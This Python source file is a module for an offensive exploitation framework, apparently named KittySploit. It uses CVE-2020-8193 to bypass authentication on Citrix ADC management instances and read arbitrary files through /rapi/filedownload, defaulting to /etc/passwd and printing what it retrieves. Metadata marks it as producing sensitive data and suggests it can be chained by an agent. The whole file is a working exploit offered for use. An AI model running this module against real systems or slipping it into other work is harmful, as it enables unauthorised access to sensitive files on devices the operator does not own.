#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2020-8193 — arbitrary file read via Citrix ADC /rapi/filedownload."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.citrix_adc import Citrix_adc

DEFAULT_FILE = "/etc/passwd"


class Module(Auxiliary, Citrix_adc):
    __info__ = {
        "name": "Citrix ADC CVE-2020-8193 file read",
        "description": (
            "Reads files from a vulnerable Citrix ADC management instance using the "
            "CVE-2020-8193 authentication bypass and /rapi/filedownload filter "
            "(PoC: jas502n/CVE-2020-8193)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2020-8193"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2020-8193",
            "https://support.citrix.com/article/CTX276688",
            "https://github.com/jas502n/CVE-2020-8193",
        ],
        "tags": ["citrix", "adc", "netscaler", "lfi", "unauth", "cve-2020-8193", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/citrix_adc_cve_2020_8193_detect"],
            },
        },
    }

    file = OptString(DEFAULT_FILE, "Absolute remote path (slashes URL-encoded in filter)", True)
    output_limit = OptInteger(12000, "Max bytes to print (0 = full body)", False, advanced=True)

    def run(self):
        print_status("Establishing ADC management session (pcidss/menu chain)…")
        rand = self.citrix_bootstrap_file_download()
        if not rand:
            print_error("Session bootstrap failed (not ADC UI, patched, or wrong base path)")
            return False

        target = str(self.file or DEFAULT_FILE).strip() or DEFAULT_FILE
        r = self.citrix_file_download(rand, target)
        if not self.citrix_is_file_download(r):
            status = int(r.status_code or 0) if r else 0
            print_error(f"File download failed (HTTP {status}); patched or invalid rand_key")
            return False

        body = r.content or b""
        limit = int(self.output_limit or 0)
        shown = body if limit <= 0 else body[:limit]
        text = shown.decode("utf-8", errors="replace")
        print_success(f"CVE-2020-8193 — read {target} ({len(body)} bytes)")
        print_status(text)
        self.set_info(
            severity="high",
            cve="CVE-2020-8193",
            file=target,
            bytes_read=len(body),
            path=self.citrix_join_path(self.citrix_base_path(), "/rapi/filedownload"),
        )
        return True